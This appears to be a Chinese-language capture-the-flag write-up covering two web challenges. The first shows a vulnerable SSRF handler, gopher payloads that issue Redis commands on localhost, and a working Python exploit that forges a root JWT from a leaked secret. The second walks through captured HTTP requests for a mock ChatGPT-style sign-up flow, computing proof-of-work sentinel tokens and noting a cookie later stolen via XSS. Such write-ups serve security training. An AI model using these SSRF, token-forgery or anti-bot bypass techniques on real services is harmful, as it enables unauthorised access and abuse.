    p = get_payload()                      # 读 Authorization: Bearer / cookie 里的 JWT
    if not p or p.get("role") != "root":
        return "who are you?", 403         # ← 必须伪造 role=root
    url = request.args.get("url", "")
    if not url:
        return "url?"
    u = urlparse(url)

    # ---- 分支一：http/https，普通 SSRF，有 Content-Type 过滤、只读 4096 ----
    if u.scheme in ("http", "https"):
        try:
            with urllib.request.urlopen(url, timeout=5) as r:
                body = r.read(4096)
                ctype = (r.headers.get("Content-Type") or "").lower()
        except Exception:
            return "request failed", 502
        if not ctype or any(k in ctype for k in ("text", "json", "xml", "javascript")):
            return body.decode("utf-8", "replace")
        return "binary resource, %d bytes" % len(body)

    # ---- 分支二：只认 gopher，其他 scheme 全拒 ----
    if u.scheme != "gopher":
        return "unsupported resource", 400

    data = urllib.parse.unquote_to_bytes(u.path[2:])   # 取 /_ 之后的字节，URL 解码成原始字节
    try:
        s = socket.create_connection((u.hostname, u.port or 70), timeout=5)  # host:port 完全可控
        s.sendall(data)                                # 原样写出，没有任何过滤
        s.settimeout(2)
        resp = b""
        while True:
            try:
                c = s.recv(4096)
                if not c:
                    break
                resp += c
            except socket.timeout:
                break
        s.close()
        return resp                                   # 原始回包直接返回
    except Exception:
        return "request failed", 502
```

gopher 分支把 payload 原样 socket 发出去，于是可以直接说 RESP。要先看键名：

```Plain Text
/admin/fetch?url=gopher%3A%2F%2F127.0.0.1%3A6379%2F_*2%250D%250A$4%250D%250AKEYS%250D%250A$1%250D%250A*%250D%250A
```

发现键名是flag

```Plain Text
*1
$4
flag
```

然后确定类型

```Plain Text
gopher://127.0.0.1:6379/_*2\r\n$4\r\nTYPE\r\n$4\r\nflag\r\n
```

发现是\+string，说明可以直接用GET

最后取值：

```Plain Text
gopher://127.0.0.1:6379/_*2\r\n$3\r\nGET\r\n$4\r\nflag\r\n
```

得到flag

```Plain Text
$41
SYC{c7412eb9-c45e-409e-a052-58571259fe0c}
```

EXP

```Python
#!/usr/bin/env python3
import base64, hashlib, hmac, json, re, sys, urllib.parse, urllib.request

BASE   = sys.argv[1] if len(sys.argv) > 1 else "http://80-6d6661e6-7a2e-4006-aecf-ce21c08dfa8a.challenge.ctfplus.cn"
SECRET = "Syc_g1t_hist0ry_2026"         

def b64(b): return base64.urlsafe_b64encode(b).rstrip(b"=")

def sign(payload, key):                  
    h  = b64(json.dumps({"alg":"HS256","typ":"JWT"}, separators=(",",":")).encode())
    p  = b64(json.dumps(payload, separators=(",",":")).encode())
    return (h + b"." + p + b"." + b64(hmac.new(key.encode(), h + b"." + p, hashlib.sha256).digest())).decode()

def get(url, headers=None):
    r = urllib.request.Request(url, headers=headers or {})
    with urllib.request.urlopen(r, timeout=10) as resp:
        return resp.read()

token = sign({"sub": "admin", "role": "root"}, SECRET)
print("[1] token:", token[:60], "...")
print("[2] /admin ->", len(get(BASE + "/admin", {"Authorization": "Bearer " + token})), "字节")

cmd   = "*2\r\n$3\r\nGET\r\n$4\r\nflag\r\n"
inner = "gopher://127.0.0.1:6379/_" + urllib.parse.quote(cmd, safe="")
url   = BASE + "/admin/fetch?url=" + urllib.parse.quote(inner, safe="")
raw   = get(url, {"Authorization": "Bearer " + token})
print("[3] redis 原始回包:", raw)

m = re.search(rb"SYC\{[^}]+\}", raw)
print("[4] flag:", m.group(0).decode() if m else "没拿到")
```



<a id="challenge-82"></a>

### token大王

本来开始是通过webtransport走udp通道，把真正的协议内容隐藏起来绕过http抓包的，但是考虑到解题情况故而降低了难度，选择了以明文的方式直接暴露协议。

`x-site` 直接给出站点身份，80 对应 app，81 对应 laoda，82 对应 auth，83 对应 sentinel，手动完成一次账号的注册会发现注册的调用链是仿照了 chatgpt 的注册链调用。抓包按照时间排序获得以下的链条顺序：

---

1. 取 csrf token

```Plain Text
GET /api/auth/csrf HTTP/1.1
Host: 80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36
Accept: */*
Accept-Language: zh-CN,zh;q=0.9
Connection: keep-alive
```

返回了如下的响应：

```Plain Text
HTTP/1.1 200 OK
Content-Length: 49
Content-Type: application/json; charset=utf-8
Set-Cookie: next-auth.csrf-token=873bfab541f559b72c6819256b552950|4e1400d0ebf830a6ab21eb7df587f89c10ad56afb2d191e4979714a8ee2618f2; HttpOnly; Path=/; SameSite=Lax
X-Site: app

{"csrfToken": "873bfab541f559b72c6819256b552950"}
```

cookie 的值是 `token|hmac` 的双提交结构，后面 signin 时要和 body 里的 `csrfToken` 对上。

---

2. 访问 providers

```Plain Text
GET /api/auth/providers HTTP/1.1
Host: 80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36
Accept: */*
Accept-Language: zh-CN,zh;q=0.9
Cookie: next-auth.csrf-token=873bfab541f559b72c6819256b552950|4e1400d0ebf830a6ab21eb7df587f89c10ad56afb2d191e4979714a8ee2618f2
Connection: keep-alive
```

返回响应：

```Plain Text
HTTP/1.1 200 OK
Content-Length: 271
Content-Type: application/json; charset=utf-8
X-Site: app

{
 "openai": {
  "id": "openai",
  "name": "OpenAI",
  "type": "oauth",
  "signinUrl": "//80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn/api/auth/signin/openai",
  "callbackUrl": "//80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn/api/auth/callback/openai"
 }
}
```

`type: oauth` 表示这一步走的是授权码，`signinUrl` 指的是发起登录的地址，`callbackUrl` 表示授权完成后回调的地址，题目仿制了 openai 所用的 NextAuth\.js 框架，前端拉起 provider 列表，再决定登录所用到的接口。

---

3. 第一次 sentinel 计算

```Plain Text
POST /backend-api/sentinel/req HTTP/1.1
Host: 83-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36
Accept: */*
Accept-Language: zh-CN,zh;q=0.9
Origin: http://80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn
Content-Type: application/json
Content-Length: 125
Connection: keep-alive

{"p": "http://80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn", "id": "oai-did", "flow": "oauth_create_account"}
```

返回响应：

```Plain Text
HTTP/1.1 200 OK
Access-Control-Allow-Credentials: true
Access-Control-Allow-Headers: content-type
Access-Control-Allow-Methods: POST, OPTIONS
Access-Control-Allow-Origin: http://80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn
Content-Length: 279
Content-Type: application/json; charset=utf-8
Vary: Origin
X-Site: sentinel

{
 "persona": "chatgpt-noauth",
 "token": "gAAAAACWyJyZXEiLDAsIjIwMjYwODEwOTEzYiJd~S",
 "expire_after": 300,
 "expire_at": 1796144097,
 "proofofwork": {
  "required": true,
  "seed": "0.8747803542089877",
  "difficulty": "0667e1"
 },
 "turnstile": {
  "required": false
 },
 "so": {
  "required": false
 }
}
```

这里我删除了 cloudflare 的拦截以及二次验证（`turnstile.required` 和 `so.required` 都为 `false`）

注意这里以gAAAAAC开头的token只是领题凭证，解 base64 出来是：

\["req",0,"20260810913b"\]

真正提交给业务接口的 `openai-sentinel-token` 是 `gAAAAAB…`开头的，由本地按 seed 枚举算出：

```Plain Text
seed       = 0.8747803542089877
difficulty = 0667e1
attempt    = 71
token      = gAAAAABWzAsMCw4LDcxLDAsMTkyMCwxMDgwLC00ODAsMCwwLDAsMCwwLDAsMCwwLDAsMCwwLDAsMCwwLDAsMCwwLDBd~S
```



4. 点击创建账号

```Plain Text
POST /api/auth/signin/openai HTTP/1.1
Host: 80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36
Accept: */*
Accept-Language: zh-CN,zh;q=0.9
Referer: http://80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn/register
Origin: http://80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn
Content-Type: application/x-www-form-urlencoded
Content-Length: 141
openai-sentinel-token: gAAAAABWzAsMCw4LDcxLDAsMTkyMCwxMDgwLC00ODAsMCwwLDAsMCwwLDAsMCwwLDAsMCwwLDAsMCwwLDAsMCwwLDBd~S
Cookie: next-auth.csrf-token=873bfab541f559b72c6819256b552950|4e1400d0ebf830a6ab21eb7df587f89c10ad56afb2d191e4979714a8ee2618f2
Connection: keep-alive

csrfToken=873bfab541f559b72c6819256b552950&callbackUrl=http%3A%2F%2F80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn%2F&json=true
```

第一步拿到的 csrfToken 与 cookie 对应上，通过 callbackUrl 跳转到首页，然后 `json=true` 使得服务端为我们返回 json 的响应而不是 302 跳转。同时看到这里的 `openai-sentinel-token` 是 `gAAAAAB` 开头的，它是通过某种算法算出来的，一般来说为了省性能，客户端会自己存储算法提前算出凭证以供服务端验证。如果运气好的话可以直接在前端找到相关的算法，进行破解实现离线运算，而恰好 chatgpt 注册的刚好就在前端暴露了这种 js 代码，里面存储了 `openai-sentinel-token` 的算法以及 cloudflare 的运行机制 而在删除了cloudflare之后，剩下的算法和我们这个题是一模一样的

返回响应：

```Plain Text
HTTP/1.1 200 OK
Content-Length: 371
Content-Type: application/json; charset=utf-8
Set-Cookie: next-auth.state=KJwjs5KAVZnwwkhU67zkhAmw8zJBWE8uuEBFU5pHIyc; HttpOnly; Path=/; SameSite=Lax
X-Site: app

{
 "url": "//82-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn/api/accounts/authorize?response_type=code&client_id=app_web_client&redirect_uri=%2F%2F80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn%2Fapi%2Fauth%2Fcallback%2Fopenai&state=KJwjs5KAVZnwwkhU67zkhAmw8zJBWE8uuEBFU5pHIyc&scope=openid+email+profile&prompt=login&screen_hint=login_or_signup"
}
```

这里的 response\_type、client\_id、redirect\_uri 等决定的是服务端以什么样的方式让你注册账号，以及注册账号所产生的信息。

---

5. 访问输入邮箱创建账号的页面

```Plain Text
GET /api/accounts/authorize?response_type=code&client_id=app_web_client&redirect_uri=%2F%2F80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn%2Fapi%2Fauth%2Fcallback%2Fopenai&state=KJwjs5KAVZnwwkhU67zkhAmw8zJBWE8uuEBFU5pHIyc&scope=openid+email+profile&prompt=login&screen_hint=login_or_signup HTTP/1.1
Host: 82-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36
Accept: */*
Accept-Language: zh-CN,zh;q=0.9
Referer: http://80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn/register
Origin: http://80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn
Connection: keep-alive
```

这里就要用到前面出现的 state、redirect\_uri 等。

返回响应：

```Plain Text
HTTP/1.1 200 OK
Content-Length: 7390
Content-Type: text/html; charset=utf-8
X-Site: auth

<!DOCTYPE html><html><head><meta charset='utf-8'><title>Create account</title>[CSS省略]</head><body>
        <div class='auth-wrap'>
            <div class='auth-card'>
                <h2>Create your account</h2>
                <p class='sub'>输入邮箱以开始注册</p>
        <form id='f' method='POST' action='/api/accounts/authorize/continue'>
            <input type='hidden' name='state' value='KJwjs5KAVZnwwkhU67zkhAmw8zJBWE8uuEBFU5pHIyc'><input type='hidden' name='redirect_uri' value='//80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn/api/auth/callback/openai'><input type='hidden' name='client_id' value='app_web_client'>
            <div class='field'><label>邮箱 / Email</label><input type='text' name='username' value='' placeholder='you@example.com'></div>
            <button class='btn' type='submit'>继续 / Continue</button>
        </form>
```

页面里三个 hidden 字段要抠出来，下一步原样带回：

---

5\.5 第二次 sentinel 计算

```Plain Text
POST /backend-api/sentinel/req HTTP/1.1
Host: 83-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36
Accept: */*
Accept-Language: zh-CN,zh;q=0.9
Origin: http://80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn
Content-Type: application/json
Content-Length: 123
Connection: keep-alive

{"p": "http://80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn", "id": "oai-did", "flow": "authorize_continue"}
```

5. 返回响应：

```Plain Text
HTTP/1.1 200 OK
Access-Control-Allow-Credentials: true
Access-Control-Allow-Headers: content-type
Access-Control-Allow-Methods: POST, OPTIONS
Access-Control-Allow-Origin: http://80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn
Content-Length: 279
Content-Type: application/json; charset=utf-8
Vary: Origin
X-Site: sentinel

{
 "persona": "chatgpt-noauth",
 "token": "gAAAAACWyJyZXEiLDAsIjIwMjYwODEwOTEzYiJd~S",
 "expire_after": 300,
 "expire_at": 1796144099,
 "proofofwork": {
  "required": true,
  "seed": "0.6384992078975468",
  "difficulty": "0667e1"
 },
 "turnstile": {
  "required": false
 },
 "so": {
  "required": false
 }
}
```

本地算出：

```Plain Text
attempt = 23
token   = gAAAAABWzAsMCw4LDIzLDAsMTkyMCwxMDgwLC00ODAsMCwwLDAsMCwwLDAsMCwwLDAsMCwwLDAsMCwwLDAsMCwwLDBd~S
```

---

6. 输入邮箱

```Plain Text
POST /api/accounts/authorize/continue HTTP/1.1
Host: 82-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36
Accept: */*
Accept-Language: zh-CN,zh;q=0.9
Referer: http://82-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn/api/accounts/authorize?response_type=code&client_id=app_web_client&redirect_uri=%2F%2F80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn%2Fapi%2Fauth%2Fcallback%2Fopenai&state=KJwjs5KAVZnwwkhU67zkhAmw8zJBWE8uuEBFU5pHIyc&scope=openid+email+profile&prompt=login&screen_hint=login_or_signup
Origin: http://80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn
Content-Type: application/x-www-form-urlencoded
Content-Length: 210
openai-sentinel-token: gAAAAABWzAsMCw4LDIzLDAsMTkyMCwxMDgwLC00ODAsMCwwLDAsMCwwLDAsMCwwLDAsMCwwLDAsMCwwLDAsMCwwLDBd~S
Connection: keep-alive

username=wp01%40x.test&state=KJwjs5KAVZnwwkhU67zkhAmw8zJBWE8uuEBFU5pHIyc&redirect_uri=%2F%2F80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn%2Fapi%2Fauth%2Fcallback%2Fopenai&client_id=app_web_client
```

返回响应：

```Plain Text
HTTP/1.1 200 OK
Content-Length: 7428
Content-Type: text/html; charset=utf-8
X-Site: auth

<!DOCTYPE html><html><head><meta charset='utf-8'><title>Create a password</title>[CSS省略]</head><body>
        <div class='auth-wrap'>
            <div class='auth-card'>
                <h2>Create a password</h2>
                <p class='sub'>为 <b>wp01@x.test</b> 设置密码</p>
        <form id='f' method='POST' action='/api/accounts/user/register'>
            <input type='hidden' name='state' value='KJwjs5KAVZnwwkhU67zkhAmw8zJBWE8uuEBFU5pHIyc'><input type='hidden' name='redirect_uri' value='//80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn/api/auth/callback/openai'><input type='hidden' name='client_id' value='app_web_client'><input type='hidden' name='username' value='wp01@x.test'>
```

页面标题变成「Create a password」，hidden 里 `username` 已填入实际邮箱。

---

6\.5 第三次 sentinel 计算

```Plain Text
POST /backend-api/sentinel/req HTTP/1.1
Host: 83-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36
Accept: */*
Accept-Language: zh-CN,zh;q=0.9
Origin: http://80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn
Content-Type: application/json
Content-Length: 129
Connection: keep-alive

{"p": "http://80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn", "id": "oai-did", "flow": "username_password_create"}
```

返回响应：

```Plain Text
HTTP/1.1 200 OK
Access-Control-Allow-Credentials: true
Access-Control-Allow-Headers: content-type
Access-Control-Allow-Methods: POST, OPTIONS
Access-Control-Allow-Origin: http://80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn
Content-Length: 278
Content-Type: application/json; charset=utf-8
Vary: Origin
X-Site: sentinel

{
 "persona": "chatgpt-noauth",
 "token": "gAAAAACWyJyZXEiLDAsIjIwMjYwODEwOTEzYiJd~S",
 "expire_after": 300,
 "expire_at": 1796144100,
 "proofofwork": {
  "required": true,
  "seed": "0.943460709300493",
  "difficulty": "0667e1"
 },
 "turnstile": {
  "required": false
 },
 "so": {
  "required": false
 }
}
```

本地算出：

```Plain Text
attempt = 41
token   = gAAAAABWzAsMCw4LDQxLDAsMTkyMCwxMDgwLC00ODAsMCwwLDAsMCwwLDAsMCwwLDAsMCwwLDAsMCwwLDAsMCwwLDBd~S
```

---

7. 设置密码

```Plain Text
POST /api/accounts/user/register HTTP/1.1
Host: 82-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36
Accept: */*
Accept-Language: zh-CN,zh;q=0.9
Referer: http://82-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn/api/accounts/authorize
Origin: http://80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn
Content-Type: application/x-www-form-urlencoded
Content-Length: 228
openai-sentinel-token: gAAAAABWzAsMCw4LDQxLDAsMTkyMCwxMDgwLC00ODAsMCwwLDAsMCwwLDAsMCwwLDAsMCwwLDAsMCwwLDAsMCwwLDBd~S
Connection: keep-alive

username=wp01%40x.test&password=pass1234&state=KJwjs5KAVZnwwkhU67zkhAmw8zJBWE8uuEBFU5pHIyc&redirect_uri=%2F%2F80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn%2Fapi%2Fauth%2Fcallback%2Fopenai&client_id=app_web_client
```

返回响应：

```Plain Text
HTTP/1.1 302 Found
Content-Length: 225
Content-Type: text/html; charset=utf-8
Location: /email-verification
Set-Cookie: otp-session=0ac569dd8a6717803f4d29f82df8aed1; HttpOnly; Path=/; SameSite=Lax
X-Site: auth

<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="/email-verification">/email-verification</a>. If not, click the link.
```

拿到 `otp-session`，后面三步都要带。



8. 打开邮箱验证页

```Plain Text
GET /email-verification HTTP/1.1
Host: 82-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36
Accept: */*
Accept-Language: zh-CN,zh;q=0.9
Referer: http://82-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn/api/accounts/user/register
Origin: http://80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn
Cookie: otp-session=0ac569dd8a6717803f4d29f82df8aed1
Connection: keep-alive
```

返回：

```Plain Text
HTTP/1.1 200 OK
Content-Length: 7157
Content-Type: text/html; charset=utf-8
X-Site: auth

<!DOCTYPE html><html><head><meta charset='utf-8'><title>Verification</title>[CSS省略]</head><body>
        <div class='auth-wrap'>
            <div class='auth-card'>
                <h2>Check your inbox</h2>
                <p class='sub'>输入邮箱收到的验证码以完成注册</p>
        <form id='f' method='POST' action='/api/accounts/email-otp/validate'>
            <div class='field'><label>验证码 / Code</label><input type='text' name='code' inputmode='numeric' placeholder='6 位数字'></div>
            <button class='btn' type='submit'>验证并注册</button>
        </form>
        <p class='hint'>验证码已发送至你的邮箱（测试环境固定为 <b>123456</b>）</p>
```

页面自己就写着验证码固定 `123456`。

---

9. 触发发验证码环节

```Plain Text
GET /api/accounts/email-otp/send HTTP/1.1
Host: 82-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36
Accept: */*
Accept-Language: zh-CN,zh;q=0.9
Referer: http://82-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn/email-verification
Origin: http://80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn
Cookie: otp-session=0ac569dd8a6717803f4d29f82df8aed1
Connection: keep-alive
```

返回：

```Plain Text
HTTP/1.1 200 OK
Content-Length: 26
Content-Type: application/json; charset=utf-8
X-Site: auth

{
 "ok": true,
 "sent": true
}
```

---

9\.5 第四次 sentinel 计算

```Plain Text
POST /backend-api/sentinel/req HTTP/1.1
Host: 83-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36
Accept: */*
Accept-Language: zh-CN,zh;q=0.9
Origin: http://80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn
Content-Type: application/json
Content-Length: 123
Connection: keep-alive

{"p": "http://80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn", "id": "oai-did", "flow": "email_otp_validate"}
```

返回响应：

```Plain Text
HTTP/1.1 200 OK
Access-Control-Allow-Credentials: true
Access-Control-Allow-Headers: content-type
Access-Control-Allow-Methods: POST, OPTIONS
Access-Control-Allow-Origin: http://80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn
Content-Length: 280
Content-Type: application/json; charset=utf-8
Vary: Origin
X-Site: sentinel

{
 "persona": "chatgpt-noauth",
 "token": "gAAAAACWyJyZXEiLDAsIjIwMjYwODEwOTEzYiJd~S",
 "expire_after": 300,
 "expire_at": 1796144102,
 "proofofwork": {
  "required": true,
  "seed": "0.34877147269268505",
  "difficulty": "0667e1"
 },
 "turnstile": {
  "required": false
 },
 "so": {
  "required": false
 }
}
```

本地算出：

```Plain Text
attempt = 42
token   = gAAAAABWzAsMCw4LDQyLDAsMTkyMCwxMDgwLC00ODAsMCwwLDAsMCwwLDAsMCwwLDAsMCwwLDAsMCwwLDAsMCwwLDBd~S
```

四个 token 只有 base64 里第 4 个数字不同（71 / 23 / 41 / 42 = attempt），其余完全一样。

---

10. 提交验证码

```Plain Text
POST /api/accounts/email-otp/validate HTTP/1.1
Host: 82-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36
Accept: */*
Accept-Language: zh-CN,zh;q=0.9
Referer: http://82-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn/email-verification
Origin: http://80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn
Content-Type: application/x-www-form-urlencoded
Content-Length: 11
openai-sentinel-token: gAAAAABWzAsMCw4LDQyLDAsMTkyMCwxMDgwLC00ODAsMCwwLDAsMCwwLDAsMCwwLDAsMCwwLDAsMCwwLDAsMCwwLDBd~S
Cookie: otp-session=0ac569dd8a6717803f4d29f82df8aed1
Connection: keep-alive

code=123456
```

注意到这里又需要算一遍 `openai-sentinel-token` 的值，所以后面我们写协议的时候更需要找到这个算法。

响应：

```Plain Text
HTTP/1.1 302 Found
Content-Length: 551
Content-Type: text/html; charset=utf-8
Location: //80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn/api/auth/callback/openai?code=ac_8bb437ca91b66cf027df75d878d2936e&state=KJwjs5KAVZnwwkhU67zkhAmw8zJBWE8uuEBFU5pHIyc
Set-Cookie: otp-session=; Expires=Thu, 01 Jan 1970 00:00:00 GMT; Max-Age=0; Path=/
X-Site: auth

<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="//80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn/api/auth/callback/openai?code=ac_8bb437ca91b66cf027df75d878d2936e&amp;state=KJwjs5KAVZnwwkhU67zkhAmw8zJBWE8uuEBFU5pHIyc">//80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn/api/auth/callback/openai?code=ac_8bb437ca91b66cf027df75d878d2936e&amp;state=KJwjs5KAVZnwwkhU67zkhAmw8zJBWE8uuEBFU5pHIyc</a>. If not, click the link.
```

我们是在 82 域上进行注册的，`code=ac_8bb437ca91b66cf027df75d878d2936e` 是一次性授权码，与 state 一样都是我们注册账号时服务端返回的校验证据，后续需要原样带回。

---

11. 用 code 换自己的会话凭证

```Plain Text
GET /api/auth/callback/openai?code=ac_8bb437ca91b66cf027df75d878d2936e&state=KJwjs5KAVZnwwkhU67zkhAmw8zJBWE8uuEBFU5pHIyc HTTP/1.1
Host: 80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36
Accept: */*
Accept-Language: zh-CN,zh;q=0.9
Referer: http://82-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn/email-verification
Origin: http://80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn
Cookie: next-auth.csrf-token=873bfab541f559b72c6819256b552950|4e1400d0ebf830a6ab21eb7df587f89c10ad56afb2d191e4979714a8ee2618f2; next-auth.state=KJwjs5KAVZnwwkhU67zkhAmw8zJBWE8uuEBFU5pHIyc
Connection: keep-alive
```

用上面发给我们的 code 和 state 通过服务端的校验，我们才能正式拿到自己的会话。

返回：

```Plain Text
HTTP/1.1 302 Found
Content-Length: 189
Content-Type: text/html; charset=utf-8
Location: /
Set-Cookie: session=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6ImRlZmF1bHQifQ.eyJzdWIiOiIyYzlhM2EyN2Q0NGIyODA1ZTg3YTIwZmVmYzczZjE3ZCIsInVzZXIiOiJ3cDAxQHgudGVzdCIsInJvbGUiOiJ1c2VyIiwiaXNfYWRtaW4iOmZhbHNlLCJwbGFuIjoiZnJlZSIsInF1b3RhIjoyMDAwLCJiYWxhbmNlIjowLCJpYXQiOjE3OTYxNDM4MDN9.aMgGTve87ZEoO11Yps1p760ojBHHZUcFFRRF2VO-xoI; Domain=challenge.ctfplus.cn; HttpOnly; Path=/; SameSite=Strict
Set-Cookie: chat_ticket=5HxsXbI7P2cBEeYjhLhp3DZz; Domain=challenge.ctfplus.cn; Path=/; SameSite=Lax
Set-Cookie: next-auth.state=; Expires=Thu, 01 Jan 1970 00:00:00 GMT; Max-Age=0; Path=/
X-Site: app

<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="/">/</a>. If not, click the link.
```

这里返回了三个 cookie：

`session` 和 `chat_ticket` 的 Domain 都是 `challenge.ctfplus.cn`（不是 host\-only 的 `80-xxx.challenge.ctfplus.cn`），所以 80 / 81 / 82 / 83 四个站都能带上它们。

`chat_ticket` 之所以没有 HttpOnly，是为了让兄弟子域（laoda/auth）的 JS 能读——这一点后面打 XSS 时会用到。

---

12. 验证登录

```Plain Text
GET /api/me HTTP/1.1
Host: 80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36
Accept: */*
Accept-Language: zh-CN,zh;q=0.9
Origin: http://80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn
Cookie: next-auth.csrf-token=873bfab541f559b72c6819256b552950|4e1400d0ebf830a6ab21eb7df587f89c10ad56afb2d191e4979714a8ee2618f2; session=eyJhbGciOi...; chat_ticket=5HxsXbI7P2cBEeYjhLhp3DZz
Connection: keep-alive
```

返回：

```Plain Text
HTTP/1.1 200 OK
Content-Length: 256
Content-Type: application/json; charset=utf-8
X-Site: app

{
 "user": "wp01@x.test",
 "role": "free",
 "is_admin": false,
 "balance": "¥0.00",
 "claims": {
  "sub": "2c9a3a27d44b2805e87a20fefc73f17d",
  "user": "wp01@x.test",
  "role": "user",
  "is_admin": false,
  "plan": "free",
  "quota": 2000,
  "balance": 0,
  "iat": 1796143803
 }
}
```

